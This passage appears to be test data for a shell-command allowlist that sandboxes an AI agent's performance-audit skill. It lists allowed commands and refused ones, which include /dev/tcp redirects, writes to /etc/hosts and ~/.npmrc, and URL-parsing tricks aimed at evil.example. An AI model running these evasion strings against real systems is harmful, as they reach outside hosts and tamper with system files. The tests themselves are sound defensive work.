        "python3 -m pytest --rootdir x",
        "python3 -m pytest 'a b'",
        "python -m timeit 'x=1'",
        "python3 https://example.com/x.py",
        "node https://example.com/x.js",
        "node http://127.0.0.1/x.js",
        "lighthouse http://127.0.0.1/ --hostname=10.0.0.1",
        "lighthouse http://127.0.0.1/ --port=9222",
        "lighthouse http://127.0.0.1/ --plugins=x",
        "lighthouse http://127.0.0.1/ --config-path=x.js",
        "lighthouse http://127.0.0.1/ --extra-headers=x",
        "lighthouse http://127.0.0.1/ --chrome-flags=--proxy-server=intranet",
        "lighthouse http://127.0.0.1/ --chrome-flags='--headless=new --proxy-server=intranet'",
        "lighthouse http://127.0.0.1/ --chrome-flags='--host-resolver-rules=MAP * 10.0.0.1'",
        "lighthouse http://127.0.0.1/ --chrome-flags --proxy-server=x",
        "lighthouse http://127.0.0.1/ https://example.com/",
        "lighthouse http://127.0.0.1/ intranet",
        "lighthouse --quiet",
        "lighthouse 'http://evil.example\\@127.0.0.1/'",
        "curl 'http://evil.example\\@127.0.0.1/'",
        "lighthouse ftp://127.0.0.1/",
        "lighthouse http://127.1/",
        "lighthouse http://0x7f.0.0.1/",
        "lighthouse http://[::ffff:10.0.0.1]/",
        "lighthouse //127.0.0.1/",
        "lighthouse 127.0.0.1:3000",
        "autocannon http://127.0.0.1/ --on-port 'npm i'",
        "autocannon -H 'x: y' http://127.0.0.1/",
        "autocannon -c http://127.0.0.1/",
        "autocannon -c 10",
        "autocannon http://127.0.0.1/ -s /tmp/x.sock",
        "autocannon --forever http://127.0.0.1/",
        "wrk -t2 -c10 -d5s http://127.0.0.1:3000/",
        "hey -n 30 http://localhost:3000/",
        "hey -x proxy.example:8080 http://localhost/",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm run",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm run -- x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm run 'a b'",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C --filter run x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C x --filter y run z",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm start --port 3",
        "kill -9 $(pgrep node)",
        "kill x",
        "wait; npm i",
        "cd",
        "cd a b",
        "cd -",
        "sleep x",
        "sleep 1 2",
        "node --cpu-prof",
        "node --expose-gc --inspect=0.0.0.0 a.js",
        "node a.py",
        "python3 a.js",
        "python3 bench.py; python3 -m pip install x",
    ],
}

# Commands an earlier version allowed outside Setup that the allowlist refuses
# until they are added.
FORMERLY_ALLOWED = [
    "uv run --offline x",
    "uv sync --offline",
    "npx --no-install a",
    "git --no-pager -C r diff",
    "docker --context x ps",
    "docker compose -f c.yml ps",
    "npm -w foo run build",
    "yarn --cwd foo run build",
    "uv --directory foo --offline sync",
    "uv --offline --directory foo run pytest",
    "poetry -C foo run pytest",
    "echo 'go to the page'",
    "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec playwright test",
    "npx --no-install playwright test",
    "uvx --offline ruff check && uv run --offline pytest",
    "pip3 --version",
    "docker-compose --version",
    "docker run --pull never --rm local-image node -v",
    "docker run --pull=never --rm local-image node -v",
    "docker compose run --pull never app node -v",
    "docker compose up --pull=never",
    "docker compose ps",
    "docker-compose run --pull never app node -v",
    "docker-compose up --pull=never",
    "docker-compose ps",
    "uv --offline pip install axe",
    "uv pip list",
    "yarn --version",
    "poetry --version",
    "conda list",
    "pip3.12 --version",
    "git submodule status",
    "uv --version",
    "docker images",
    "docker image ls",
    "playwright --version",
    "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec playwright --version",
]

# Each allowlisted form, allowed in and out of Setup.
ALLOWED = [
    "curl http://localhost:1/",
    "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec lighthouse http://127.0.0.1:3000/",
    "node bench.js",
    'hyperfine "node a.js"',
    "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm vitest bench",
    "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec vitest bench",
    "RUSTUP_AUTO_INSTALL=0 cargo bench --offline",
    "RUSTUP_AUTO_INSTALL=0 cargo test --frozen",
    "GOPROXY=off GONOPROXY=none go test -bench=. ./...",
    "GOTOOLCHAIN=local go test -mod=vendor ./...",
    "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm lighthouse http://127.0.0.1:3000",
    'python3 "${CLAUDE_SKILL_DIR}/checks.py" evaluate <file>',
    "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C $B/perf-tools exec ...",
    'env -i PATH="$PATH" HOME="$B/home" PROBE_MODULES="$B/perf-tools" timeout 120 node <probe folder>/probe.js --url http://127.0.0.1:<port>/ --screen home --state populated --width 1280 --theme light --out $B/perf/preflight.json',
    'env -i pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false PATH="$PATH" HOME="$B/home" CHROME_PATH="<chromium binary>" timeout 180 pnpm -C $B/perf-tools exec lighthouse http://127.0.0.1:<port>/ --only-categories=performance --output=json --output-path=$B/perf/<build>-<n>.json --chrome-flags="--headless=new" --quiet',
    "node --version",
    "node --expose-gc bench.mjs --runs 10",
    "time node bench.js",
    "time -p node bench.js",
    "nice -n 5 node bench.js",
    "nice node bench.js",
    "timeout 60 node bench.js",
    "env CI=1 node bench.js",
    "CI=1 NODE_ENV=production node bench.js",
    "python3 bench.py",
    "python3.12 -m pytest --benchmark-only",
    'pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C "$B/perf/<build>" run build',
    'pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C "$B/perf/<build>" start',
    "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm run bench -- --quick",
    "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm --dir app exec node x.js",
    "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C app vitest bench --run",
    "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec vitest --version",
    "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm --version",
    "lighthouse http://localhost:3000/ --quiet",
    "autocannon -c 10 -d 5 http://127.0.0.1:3000/",
    "curl -sS -o /dev/null -w '%{time_total}' http://127.0.0.1:3000/",
    "curl -s http://127.0.0.1:3000/ | node x.js",
    "curl -sf -H 'Accept: text/html' -X GET http://[::1]:8080/",
    "hyperfine -w 3 -r 10 --export-json $B/perf/h.json 'node a.js' 'node b.js'",
    "hyperfine -N --warmup 3 'GOPROXY=off GONOPROXY=none go test ./...'",
    "hyperfine -p 'pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm run build' 'node a.js'",
    "RUSTUP_AUTO_INSTALL=0 cargo run --offline --release -- --iterations 10",
    "RUSTUP_AUTO_INSTALL=0 cargo build --frozen --release",
    "RUSTUP_AUTO_INSTALL=0 cargo --version",
    "GOPROXY=off GONOPROXY=none go build ./...",
    "env GOPROXY=off GONOPROXY=none go test -bench=. -benchmem ./...",
    "GOPROXY=off GONOPROXY=none GOTOOLCHAIN=local go test ./...",
    "GOTOOLCHAIN=local go run -mod=vendor .",
    "GOMAXPROCS=4 GOPROXY=off GONOPROXY=none go test -bench=. ./...",
    "GOPROXY=off GONOPROXY=none go test -mod=vendor ./...",
    "GOTOOLCHAIN=local go version",
    "cd $B/perf/<build> && pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm start &",
    "node server.js > $B/perf/server.log 2>&1 &",
    "kill $PID",
    "kill -TERM %1",
    "wait",
    "sleep 2",
    "cd app; node bench.js",
    "node a.js && node b.js || node c.js",
    "$ node bench.js",
    "http://127.0.0.1:3000/",
    "node bench.js 2> $B/err.log",
    "node bench.js >> $B/out.txt",
    "node a.js\tb c",
    "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec autocannon -c 10 -d 5 -j http://127.0.0.1:3000/",
    "RUSTUP_AUTO_INSTALL=0 cargo bench --offline -p core --bench parse -- --sample-size 10",
    "GOPROXY=off GONOPROXY=none go test -run=^$ -bench=. -benchmem -count=10 ./pkg/...",
    "GOPROXY=off GONOPROXY=none go test -bench=. ./... -args -x y",
    "GOPROXY=off GONOPROXY=none go run ./cmd/bench --n 10",
    "GOPROXY=off GONOPROXY=none go build -o $B/bin/app ./cmd/app",
    "python3 -m pytest --benchmark-only --benchmark-json=$B/b.json tests/bench",
    "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec vitest bench --run --outputJson=$B/v.json parse",
    'pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec lighthouse http://localhost:3000/ --chrome-flags="--headless=new --no-sandbox" --preset=desktop --quiet',
]

# Inline code spans: (span, is it a command).
SPAN_CASES = [
    ("exec", False),
    ("list", False),
    ("yarn", False),
    ("env", False),
    ("time", False),
    ("probe.js", False),
    ("localhost", False),
    ("checks.py hosts <file>", False),
    ("checks.py evaluate", False),
    ('missing: "tool"', False),
    ('"error": "<the tool\'s message>"', False),
    ("key: perf:<check_id>:<first evidence ref>", False),
    ("/perf-audit [--scope <path>]", False),
    ("domain: perf", False),
    ('audits["largest-contentful-paint"]', False),
    ('"tool": "lighthouse"', False),
    ("${CLAUDE_SKILL_DIR}/shared", False),
    ("https://example.com/", True),
    ("http://127.0.0.1:3000/", True),
    ("time npx foo", True),
    ("env CI=1 pip install x", True),
    ("xargs pnpm add", True),
    ("sh -c 'uvx ruff'", True),
    ("foo pip install x", True),
    ("watch -n 1 pip install x", True),
    ("caffeinate npm i", True),
    ("FOO=1 ./bench.sh", True),
    ("./bench.sh --fast", True),
    ("$ mytool fetch all", True),
    ("/usr/bin/pip3 install x", True),
    ("pip3.12 install axe", True),
    ("python3 -m pip install x", True),
    ("git archive", True),
    ("pnpm -C $B/perf-tools exec ...", True),
    ("node bench.js", True),
    ("mytool fetch all", False),
    ("echo $(pip install x)", True),
    ('echo "$(uvx foo)"', True),
    ("(cd x && npm ci)", True),
]

# The wrapper every command outside Setup runs under.
RUN = 'python3 "${CLAUDE_SKILL_DIR}/isolate.py" run $B/net --'

# Markdown shapes: (label, document, is a problem reported).
MARKDOWN_SHAPES = [
    (
        "continuation joined",
        "## Run\n\n```sh\nnode a.js \\\n  && git fetch\n```\n",
        True,
    ),
    (
        "continuation of an allowed command",
        f"## Run\n\n```sh\n{RUN} \\\n  timeout 60 \\\n  node a.js \\\n  --flag\n```\n",
        False,
    ),
    (
        "comment and blank lines in a fence",
        f"## Run\n\n```sh\n# measure\n\n{RUN} node a.js\n```\n",
        False,
    ),
    ("prompt in a fence", "## Run\n\n```console\n$ pip install x\n```\n", True),
    (
        "a fence with another language is still commands",
        '## Run\n\n```json\n{"a": 1}\n```\n',
        True,
    ),
    ("tilde fence", "## Run\n\n~~~\npnpm add x\n~~~\n", True),
    (
        "a tilde line does not close a backtick fence",
        "## Run\n\n```sh\nnode a.js\n~~~\npip install x\n```\n",
        True,
    ),
    (
        "a shorter marker does not close a longer fence",
        "## Run\n\n````sh\nnode a.js\n```\npip install x\n````\n",
        True,
    ),
    ("an unclosed fence", "## Run\n\n```sh\nnode a.js\npip install x\n", True),
    ("a fence in a blockquote", "## Run\n\n> ```sh\n> pip install x\n> ```\n", True),
    (
        "a fence in a list item",
        "## Run\n\n1. Do:\n\n   ```sh\n   pip install x\n   ```\n",
        True,
    ),
    ("a double-backtick span", "## Run\n\nRun ``echo `docker pull x` `` now.\n", True),
    (
        "a heading in a fence does not open Setup",
        "## Run\n\n```sh\n## Setup\npip install x\n```\n",
        True,
    ),
    (
        "a heading in a fence does not end Setup",
        "## Setup\n\n```sh\n## Run\npip install x\n```\n",
        False,
    ),
    (
        "a deeper Setup heading is not Setup",
        "### Setup\n\n```sh\npnpm install\n```\n",
        True,
    ),
    (
        "after Setup ends",
        "## Setup\n\nx\n\n## Measure\n\n```sh\npnpm install\n```\n",
        True,
    ),
    (
        "prose is not a command",
        "## Run\n\nDo not run pnpm view or git fetch; see `exec`, `yarn`, `probe.js`.\n",
        False,
    ),
    (
        "a lone loopback URL",
        "## Run\n\nOpen `http://127.0.0.1:3000/` and\n\n```\nhttp://localhost:3000/\n```\n",
        False,
    ),
    ("a lone remote URL", "## Run\n\nOpen `https://example.com/`.\n", True),
    (
        "a remote host in Setup",
        "## Setup\n\n```sh\ncurl https://example.com/tool.tgz\n```\n",
        True,
    ),
    (
        "an install in Setup",
        "## Setup\n\n```sh\npnpm install\nplaywright install chromium\n```\n",
        False,
    ),
    (
        "an escaped backslash ends the line: the next line runs on its own",
        "## Run\n\n```sh\nnode a.js \\\\\npnpm install\n```\n",
        True,
    ),
    (
        "a backslash in a comment does not continue the line",
        "## Run\n\n```sh\nnode a.js # \\\npnpm install\n```\n",
        True,
    ),
    (
        "a backslash in single quotes does not continue the line",
        "## Run\n\n```sh\nnode a.js '\\\npnpm install\n```\n",
        True,
    ),
    (
        "a backslash and a space is an escaped space, not a continuation",
        "## Run\n\n```sh\nnode a.js \\   \npnpm add x\n```\n",
        True,
    ),
    (
        "a backslash and a tab is not a continuation",
        "## Run\n\n```sh\nnode a.js \\\t\npnpm add x\n```\n",
        True,
    ),
    (
        "a backslash before a CRLF is not a continuation",
        "## Run\n\n```sh\r\nnode a.js \\\r\npnpm add x\r\n```\r\n",
        True,
    ),
    (
        "a CRLF block of allowed commands",
        f"## Run\n\n```sh\r\n{RUN} node a.js\r\n{RUN} node b.js\r\n```\r\n",
        False,
    ),
    (
        "a continuation after a comment-like word in an argument",
        f"## Run\n\n```sh\n{RUN} node a.js a#b \\\n  --flag\n```\n",
        False,
    ),
]


# Words the shell expands before the command runs: (command, the word named in
# the refusal), by class.
EXPANDING_WORDS = {
    "brace": [
        (
            "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C {x,add} exec node a.js",
            "{x,add}",
        ),
        (
            "GOTOOLCHAIN=local go build -mod=vendor -o {x,-mod=mod} ./...",
            "{x,-mod=mod}",
        ),
        ("curl -H {x,evil.example} http://127.0.0.1/", "{x,evil.example}"),
        ("node a.js {1..3}", "{1..3}"),
        (
            "node a.js http://127.0.0.1{,.evil.example}/",
            "http://127.0.0.1{,.evil.example}/",
        ),
    ],
    "parameter": [
        ("node a.js $X", "$X"),
        ("node a.js ${X}", "${X}"),
        ("node a.js ${B:-x}", "${B:-x}"),
        ("node a.js $BX", "$BX"),
        ("node a.js $1", "$1"),
        ("node a.js $'x'", "$'x'"),
        ('node a.js $"x"', '$"x"'),
        ('node a.js "$X"', '"$X"'),
        ("node a.js $B$X", "$B$X"),
        (
            "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C $DIR exec node a.js",
            "$DIR",
        ),
    ],
    "glob": [
        ("node a.js *.js", "*.js"),
        ("node a.js a?", "a?"),
        ("node a.js [ab]", "[ab]"),
        ("node a.js http://127.0.0.1/?a=b", "http://127.0.0.1/?a=b"),
    ],
    "tilde": [
        ("node a.js ~/x", "~/x"),
        ("node a.js ~", "~"),
        ("PORT=~/x node a.js", "PORT=~/x"),
    ],
    "backslash escape": [
        ("node a.js a\\ b", "a\\"),
        ("node a.js a\\;b", "a\\"),
        ('node a.js "a\\"b"', '"a\\"b"'),
        ('node a.js "a\\$B"', '"a\\$B"'),
        ("node a.js 2>/dev/t\\cp/203.0.113.5/80", "/dev/t\\cp/203.0.113.5/80"),
    ],
}
# Variables that redirect a tool to a config file, a binary or a module path.
CONFIG_ENVIRONMENT = (
    "HOME=./x curl http://127.0.0.1/",
    "HOME=/tmp/x node a.js",
    "PATH=./bin node a.js",
    "PATH=$B/bin node a.js",
    "TMPDIR=./x node a.js",
    "PROBE_MODULES=./m node a.js",
    "CHROME_PATH=./chrome node a.js",
    "XDG_CONFIG_HOME=./x curl http://127.0.0.1/",
    "NPM_CONFIG_REGISTRY=x pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm run bench",
    "npm_config_registry=x pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm run bench",
    "CARGO_HOME=x cargo bench --offline",
    "GOPATH=x GOPROXY=off GONOPROXY=none go test ./...",
    "GOENV=x GOPROXY=off GONOPROXY=none go test ./...",
    "CURL_HOME=x curl http://127.0.0.1/",
    "NODE_OPTIONS=--import=x node a.js",
    "env HOME=./x curl http://127.0.0.1/",
)


# Round 2: what the shell passes versus what the reader sees. Each group is
# refused outside Setup; ALLOWED_ROUND2 is allowed everywhere; HOSTS_ROUND2 is
# (command, a host that is not loopback is found).
REFUSED_ROUND2 = {
    "verifier": [
        "curl -m 2 > /dev/null example.sh http://127.0.0.1/",
        "curl -m 2 > /dev/null 1572395042 http://127.0.0.1/",
        "curl -m 2 > /dev/null 0x5db8d822 http://127.0.0.1/",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C 2 >/dev/null dlx start",
        "CHROME_PATH=/opt/homebrew/bin/wget lighthouse http://127.0.0.1/",
        "node a.js >&3",
    ],
    "a number that is an argument, not a file descriptor": [
        "curl -m 2 >/dev/null example.sh http://127.0.0.1/",
        "curl -m 1 >> out.txt intranet http://127.0.0.1/",
        "curl -o 2 > /dev/null intranet http://127.0.0.1/",
        "curl -X 2 > /dev/null intranet http://127.0.0.1/",
        "curl -H 1 > /dev/null intranet http://127.0.0.1/",
        "curl -d 2 >& 1 intranet http://127.0.0.1/",
        "curl -w 1 &> out intranet http://127.0.0.1/",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C 1 > out add x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm --dir 2 >> out install",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C 2 > out exec pnpm -C 2 > out add x",
        "autocannon -c 2 > out -H http://127.0.0.1/",
        "cargo bench --offline -p 2 > out --config x",
        "cargo run --offline -j 1 > out --registry x",
        "GOPROXY=off GONOPROXY=none go build -o 2 > out -exec ./...",
        "python3 -m pytest -k 1 > out -p pip",
        "hyperfine -w 2 > out 'npm i' 'node a.js'",
        "hyperfine --export-json 2 > out -S 'node a.js'",
        "nice -n 2 > out pip install x",
        "timeout 2 > out pip install x",
        "curl -m '2'> /dev/null intranet http://127.0.0.1/",
        'curl -m "2">/dev/null intranet http://127.0.0.1/',
        "curl -m x2>/dev/null intranet http://127.0.0.1/",
        "curl -m 2 2>/dev/null intranet http://127.0.0.1/",
    ],
    "redirect operators and descriptors": [
        "node a.js >&3",
        "node a.js 3>&1",
        "node a.js 3> out",
        "node a.js 0> out",
        "node a.js 10>&1",
        "node a.js 2>&-",
        "node a.js >&-",
        "node a.js >& out",
        "node a.js 2>& out",
        "node a.js &>> out",
        "node a.js >| out",
        "node a.js 2>| out",
        "node a.js <> out",
        "node a.js 2<> out",
        "node a.js < in",
        "node a.js 0< in",
        "node a.js << EOF",
        "node a.js <<< x",
        "node a.js <&0",
        "node a.js 2>",
        "node a.js >",
        "node a.js 2>&",
        "node a.js 2> > out",
        "node a.js 2>&1>&3",
        "node a.js > /etc/hosts",
        "node a.js 2> /dev/stderr",
        "node a.js > /dev/tcp/10.0.0.1/80",
        "node a.js > ~/.npmrc",
        "node a.js; > out",
        "node a.js | 2> out",
        "node a.js 2>&1 pip install x; pip install x",
        "node a.js 1>&2 | pip install x",
        "2>&1",
        "> out",
        "2> out pip install x",
        "1> out pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm add x",
        "__FD2__ > out node a.js",
        "curl -m __FD2__ > out intranet http://127.0.0.1/",
        "curl -m 2 __FD2__ intranet http://127.0.0.1/",
    ],
    "a placeholder the shell would read as redirections": [
        "curl -d <a> -s -H intranet http://127.0.0.1/",
        "curl -o <a> -s -H intranet http://127.0.0.1/",
        "curl -d <a>x -H intranet http://127.0.0.1/",
        "curl http://127.0.0.1:<port> -H intranet",
        "curl http://127.0.0.1/<path> -H intranet",
        "curl -H x<a> -s intranet http://127.0.0.1/",
        "curl <a> http://127.0.0.1/",
        "curl -m <n> http://127.0.0.1/",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C $B/perf/<build> run add evil",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C <dir> run add evil",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C $B/perf/<build> run build",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C $B/perf/<build> start",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C x<a> exec node x.js",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C <dir>x start",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm run <script>",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm run x<a> add",
        "lighthouse http://127.0.0.1:<port> --quiet",
        "lighthouse <url>",
        "lighthouse http://<host>/",
        "lighthouse http://127.0.0.1/ --output-path=<file>",
        "lighthouse http://127.0.0.1/ --output-path=$B/<file>",
        "autocannon -c <n> http://127.0.0.1/",
        "cargo bench --offline -p <pkg> --config x",
        "cargo bench --offline <filter> -p x",
        "GOPROXY=off GONOPROXY=none go build -o <out> ./...",
        "python3 -m pytest -k <expr> x",
        "hyperfine --export-json <file> 'node a.js'",
        "hyperfine 'curl -d <a> -s -H intranet http://127.0.0.1/'",
        "hyperfine -p 'pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C $B/<b> run add x' 'node a.js'",
        "CHROME_PATH=<chromium binary> lighthouse http://127.0.0.1/",
        "CHROME_PATH=<x> pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec lighthouse http://127.0.0.1/",
        "HOME=$B/<x> node a.js",
        "TMPDIR=<x> node a.js",
        "PORT=<port> node a.js",
        "timeout <n> node a.js",
        "CHROME_PATH=__PH_3c783e__ lighthouse http://127.0.0.1/",
        "curl -d __PHE_3c613e__ http://127.0.0.1/",
        "CHROME_PATH=__PLACEHOLDER0__ lighthouse http://127.0.0.1/",
    ],
    "a URL or host in a typed position": [
        "curl example.sh",
        "curl bun.sh/install",
        "curl install.py",
        "curl README.md",
        "curl 1572395042",
        "curl 0x5db8d822",
        "curl 0x5d.0xb8.0xd8.0x22",
        "curl 0135.0270.0330.042",
        "curl 93.184.216.34",
        "curl 93.12110882",
        "curl 127.1",
        "curl 2130706433",
        "curl 0x7f000001",
        "curl 017700000001",
        "curl localhost",
        "curl localhost:3000",
        "curl 127.0.0.1",
        "curl [::1]",
        "curl //127.0.0.1/",
        "curl http://2130706433/",
        "curl http://0x7f000001/",
        "curl http://0x7f.0.0.1/",
        "curl http://0177.0.0.1/",
        "curl http://127.1/",
        "curl http://127.0.1/",
        "curl http://127.0.0.01/",
        "curl http://127.0.0.256/",
        "curl http://127.0.0.1./",
        "curl http://localhost./",
        "curl http://LOCALHOST/",
        "curl HTTP://127.0.0.1/",
        "curl http://app.localhost/",
        "curl http://evil.example.localhost/",
        "curl 'http://evil.example%2f.localhost/'",
        "curl http://localhost.evil.example/",
        "curl http://127.0.0.1.evil.example/",
        "curl http://127.0.0.1@evil.example/",
        "curl http://localhost:80@evil.example/",
        "curl http://evil.example#@127.0.0.1/",
        "curl 'http://evil.example\\@127.0.0.1/'",
        "curl 'http://127.0.0.1\\@evil.example/'",
        "curl http://127.0.0.1:80:evil.example/",
        "curl http://127.0.0.1:99999999/",
        "curl http://127.0.0.1:/",
        "curl http://[::1/",
        "curl http://[::ffff:127.0.0.1]/",
        "curl http://[0:0:0:0:0:0:0:1]/",
        "curl http://[::1%25lo0]/",
        "curl http://[::2]/",
        "curl http://[fe80::1]/",
        "curl http://0/",
        "curl http://0.0.0.0/",
        "curl http://127.0.0.1,evil.example/",
        "curl 'http://127.0.0.1 evil.example/'",
        "curl 'http://{127.0.0.1,evil.example}/'",
        "curl 'http://127.0.0.1/ http://evil.example/'",
        "curl ftp://127.0.0.1/",
        "curl file:///etc/hosts",
        "curl gopher://127.0.0.1/",
        "curl http://127.0.0.1/ evil",
        "curl http://127.0.0.1/ a.js",
        "curl http://127.0.0.1/ ./a.sh",
        "curl http://127.0.0.1/ 80",
        "curl -m evil.example http://127.0.0.1/",
        "curl -m 5s http://127.0.0.1/",
        "curl -X get http://127.0.0.1/",
        "curl -X http://evil.example/ http://127.0.0.1/",
        "curl -o http://evil.example/ http://127.0.0.1/",
        "curl -o /etc/hosts http://127.0.0.1/",
        "curl -o -x http://127.0.0.1/",
        "curl --max-time=5 http://127.0.0.1/",
        "curl --url http://127.0.0.1/",
        "curl --url=http://evil.example/ http://127.0.0.1/",
        "curl -shttp://evil.example/ http://127.0.0.1/",
        "lighthouse http://127.0.0.1/ http://localhost/",
        "lighthouse http://127.0.0.1/ a.html",
        "lighthouse a.html",
        "lighthouse example.sh",
        "lighthouse 2130706433",
        "lighthouse http://127.0.0.1/ --output-path=http://evil.example/x",
        "lighthouse http://127.0.0.1/ --output=json://x",
        "lighthouse http://127.0.0.1/ --preset=http://evil.example/",
        "lighthouse http://127.0.0.1/ --output-path=/etc/x",
        "lighthouse http://127.0.0.1/ --only-audits=a,b --view",
        "autocannon http://127.0.0.1/ http://localhost/",
        "autocannon localhost:3000",
        "autocannon -c ten http://127.0.0.1/",
        "autocannon -m get http://127.0.0.1/",
        "autocannon -d 5s http://127.0.0.1/",
        "autocannon example.sh",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec vitest bench https://example.com/x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec vitest bench --compare=https://example.com/x",
        "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm exec vitest bench @file",
        "python3 -m pytest https://example.com/x",
        "python3 -m pytest @args.txt",
        "python3 -m pytest --benchmark-json=http://evil.example/x",
        "python3 -m pytest -k 'a; b'",
        "cargo bench --offline https://example.com/x",
        "cargo bench --offline -p https://github.com/a/b",
        "cargo bench --offline --manifest-path https://example.com/Cargo.toml",
        "cargo bench --offline --manifest-path /etc/Cargo.toml",
        "cargo bench --offline --features=http://x",
        "cargo test --frozen -j many",
        "GOPROXY=off GONOPROXY=none go test -tags=x://y ./...",
        "GOPROXY=off GONOPROXY=none go build -o /usr/local/bin/x ./...",
        "GOPROXY=off GONOPROXY=none go test example.sh",
        "GOPROXY=off GONOPROXY=none go test 2130706433",
        "hyperfine --export-json http://evil.example/x 'node a.js'",
        "hyperfine --export-json /etc/x 'node a.js'",
        "hyperfine 'curl example.sh'",
        "hyperfine -p 'curl -m 2 > /dev/null example.sh http://127.0.0.1/' 'node a.js'",
        "node https://example.com/a.js",
        "python3 https://example.com/a.py",
    ],
    "an environment value that names a binary or a host": [
        "CHROME_PATH=/opt/homebrew/bin/wget lighthouse http://127.0.0.1/",
        "CHROME_PATH=/usr/bin/curl lighthouse http://127.0.0.1/",
        "CHROME_PATH=/usr/bin/env lighthouse http://127.0.0.1/",
        "CHROME_PATH=/Applications/Evil.app/Contents/MacOS/Evil lighthouse http://127.0.0.1/",
        "CHROME_PATH=$B/tools/wget lighthouse http://127.0.0.1/",
        "CHROME_PATH=$B/x.sh lighthouse http://127.0.0.1/",
        "CHROME_PATH=chromium lighthouse http://127.0.0.1/",
        "CHROME_PATH=./chromium lighthouse http://127.0.0.1/",
        "CHROME_PATH=wget lighthouse http://127.0.0.1/",
        "CHROME_PATH=/tmp/chromium lighthouse http://127.0.0.1/",
        "CHROME_PATH=/home/x/chromium lighthouse http://127.0.0.1/",
        "CHROME_PATH=/usr/bin/../../tmp/chromium lighthouse http://127.0.0.1/",
        "CHROME_PATH=$B/../chromium lighthouse http://127.0.0.1/",
        "CHROME_PATH=/usr/bin/chromium-wrapper lighthouse http://127.0.0.1/",
        "CHROME_PATH=/usr/bin/notchromium lighthouse http://127.0.0.1/",
        "CHROME_PATH='/usr/bin/chromium --proxy-server=x' lighthouse http://127.0.0.1/",
        "CHROME_PATH=/usr/bin/chromium/ lighthouse http://127.0.0.1/",
        "CHROME_PATH=$HOME/chromium lighthouse http://127.0.0.1/",
        "CHROME_PATH= lighthouse http://127.0.0.1/",
        "PATH=$B/bin:$PATH node a.js",
        "PATH=/tmp node a.js",
        "PATH=. node a.js",
        "HOME=/tmp node a.js",
        "HOME=. node a.js",
        "TMPDIR=/etc node a.js",
        "PROBE_MODULES=/tmp/x node a.js",
        "PROBE_MODULES=$B/../x node a.js",
        "HOST=intranet node server.js",
        "HOST=evil.example node server.js",
        "HOST=0.0.0.0 node server.js",
        "HOST=2130706433 node server.js",
        "HOST=localhost.evil node server.js",
        "PORT=80:evil node server.js",
        "CI=$X node a.js",
        "NODE_ENV='a b' node a.js",
        "LANG=/x node a.js",
        "TZ=:/etc/x node a.js",
        "EDITOR=wget node a.js",
        "SHELL=/bin/x node a.js",
        "BROWSER=wget node a.js",
        "PUPPETEER_EXECUTABLE_PATH=/usr/bin/wget node a.js",
        "PLAYWRIGHT_BROWSERS_PATH=/tmp node a.js",
        "LIGHTHOUSE_CHROMIUM_PATH=/usr/bin/wget lighthouse http://127.0.0.1/",
